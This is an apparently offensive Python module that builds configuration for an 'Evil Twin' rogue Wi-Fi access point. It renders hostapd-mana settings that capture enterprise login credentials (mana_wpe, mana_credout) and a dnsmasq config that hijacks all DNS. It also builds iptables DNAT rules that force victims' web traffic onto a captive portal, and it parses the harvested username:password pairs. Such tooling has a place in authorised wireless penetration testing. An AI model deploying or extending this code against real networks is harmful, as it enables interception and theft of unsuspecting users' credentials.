"""Pure config renderers for the external Evil Twin tools.

These functions only build text/argument lists; they never spawn processes.
That keeps config generation unit-testable without root or radio hardware.
"""

from __future__ import annotations

import re
import shlex
from pathlib import Path

from ..config.models import EvilTwinConfig, WpaMode

_IW_TYPE_RE = r"type\s+(\S+)"
_IW_PHY_RE = re.compile(r"^phy#(\d+)", re.IGNORECASE)
_IW_INTERFACE_RE = re.compile(r"^\s*Interface\s+(\S+)", re.IGNORECASE)
_IW_MODE_RE = re.compile(r"^\s*\*\s*(\S+)")


def netmask_from_prefix(prefix: int) -> str:
    """Return a dotted IPv4 netmask for a CIDR prefix length."""

    if not 0 <= prefix <= 32:
        raise ValueError(f"invalid IPv4 prefix length: {prefix}")
    mask = (0xFFFFFFFF << (32 - prefix)) & 0xFFFFFFFF
    return ".".join(str((mask >> shift) & 0xFF) for shift in (24, 16, 8, 0))


def render_hostapd(
    config: EvilTwinConfig,
    *,
    interface: str,
    ssid: str,
    channel: int,
    credout: Path | None = None,
) -> str:
    """Render a hostapd or hostapd-mana configuration file."""

    hostapd = config.hostapd
    lines: list[str] = [
        f"interface={interface}",
        "driver=nl80211",
        f"ssid={ssid}",
        f"hw_mode={hostapd.hw_mode}",
        f"channel={channel}",
        "auth_algs=1",
        "wmm_enabled=1",
        "ignore_broadcast_ssid=0",
        f"country_code={hostapd.country_code}",
    ]

    if hostapd.wpa_mode is WpaMode.ENTERPRISE:
        lines.extend(
            [
                "wpa=2",
                "wpa_key_mgmt=WPA-EAP",
                "wpa_pairwise=CCMP",
                "rsn_pairwise=CCMP",
                "ieee8021x=1",
                "eap_server=1",
                "eapol_version=1",
            ]
        )
        if hostapd.mana_wpe:
            lines.append("mana_wpe=1")
        if credout is not None:
            lines.append(f"mana_credout={credout}")
    else:
        passphrase = hostapd.wpa_passphrase
        lines.extend(
            [
                "wpa=2",
                "wpa_key_mgmt=WPA-PSK",
                f"wpa_passphrase={passphrase}",
                "rsn_pairwise=CCMP",
            ]
        )

    return "\n".join(lines) + "\n"


def render_dnsmasq(
    config: EvilTwinConfig,
    *,
    interface: str,
    portal_ip: str | None = None,
) -> str:
    """Render a dnsmasq config that hands out leases and hijacks DNS."""

    portal = config.portal
    address = portal_ip or portal.ip
    mask = netmask_from_prefix(portal.netmask)
    lines = [
        f"interface={interface}",
        "bind-interfaces",
        "except-interface=lo",
        "no-resolv",
        "no-hosts",
        f"dhcp-range={portal.dhcp_start},{portal.dhcp_end},{mask},{portal.lease_time}",
        f"dhcp-option=3,{address}",
        f"dhcp-option=6,{address}",
        f"address=/#/{address}",
        "dhcp-authoritative",
        "log-dhcp",
        "log-queries",
    ]
    return "\n".join(lines) + "\n"


def iptables_rule_args(
    action: str,
    *,
    ap_interface: str,
    portal_ip: str,
    portal_port: int,
    binary: str = "iptables",
    comment: str | None = None,
) -> list[str]:
    """Return a full iptables command for ``action`` (``-C``/``-A``/``-D``).

    A unique ``comment`` tags the rule so a crashed session can be cleaned up
    without matching (and deleting) another session's rule.
    """

    if action not in {"-C", "-A", "-D"}:
        raise ValueError(f"unsupported iptables action: {action}")
    args = [
        binary,
        "-w",
        "-t",
        "nat",
        action,
        "PREROUTING",
        "-i",
        ap_interface,
        "-p",
        "tcp",
        "--dport",
        "80",
    ]
    if comment:
        args.extend(["-m", "comment", "--comment", comment])
    args.extend(
        [
            "-j",
            "DNAT",
            "--to-destination",
            f"{portal_ip}:{portal_port}",
        ]
    )
    return args


def iptables_list_args(*, binary: str = "iptables") -> list[str]:
    """Return the command that lists the NAT PREROUTING chain."""

    return [binary, "-w", "-t", "nat", "-S", "PREROUTING"]


def iptables_delete_args(rule: str, *, binary: str = "iptables") -> list[str] | None:
    """Turn one ``-S PREROUTING`` line into an equivalent ``-D`` command."""

    try:
        tokens = shlex.split(rule)
    except ValueError:
        return None
    if len(tokens) < 3 or tokens[0] != "-A":
        return None
    return [binary, "-w", "-t", "nat", "-D", *tokens[1:]]


def parse_mana_credentials(text: str) -> list[tuple[str, str]]:
    """Parse ``hostapd-mana`` ``mana_credout`` lines into ``(user, password)``.

    The file format is one ``username:password`` pair per line. Blank lines and
    ``#`` comments are ignored; malformed lines are skipped rather than guessed.
    """

    entries: list[tuple[str, str]] = []
    for raw in text.splitlines():
        line = raw.strip()
        if not line or line.startswith("#"):
            continue
        if ":" in line:
            username, password = line.split(":", 1)
        elif "\t" in line:
            username, password = line.split("\t", 1)
        else:
            continue
        username = username.strip()
        password = password.strip()
        if password:
            entries.append((username, password))
    return entries


def parse_iw_dev_phys(text: str) -> dict[str, int]:
    """Map interface names to their ``phy#N`` index from ``iw dev`` output."""

    phy: int | None = None
    mapping: dict[str, int] = {}
    for line in text.splitlines():
        phy_match = _IW_PHY_RE.match(line.strip())
        if phy_match:
            phy = int(phy_match.group(1))
            continue
        interface_match = _IW_INTERFACE_RE.match(line)
        if interface_match and phy is not None:
            mapping[interface_match.group(1)] = phy
    return mapping


def parse_iw_supported_modes(text: str) -> set[str]:
    """Return the lowercase interface modes advertised by ``iw list``."""

    modes: set[str] = set()
    in_modes = False
    mode_indent = 0
    for line in text.splitlines():
        stripped = line.strip()
        if "supported interface modes" in line.lower():
            in_modes = True
            mode_indent = len(line) - len(line.lstrip())
            continue
        if not in_modes:
            continue
        if not stripped:
            continue
        indent = len(line) - len(line.lstrip())
        if indent <= mode_indent:
            in_modes = False
            continue
        mode_match = _IW_MODE_RE.match(line)
        if mode_match:
            modes.add(mode_match.group(1).strip().lower())
    return modes


def interface_mode(iw_output: str) -> str | None:
    """Extract ``type <mode>`` from ``iw dev <if> info`` output."""

    match = re.search(_IW_TYPE_RE, iw_output)
    return match.group(1).strip().lower() if match else None
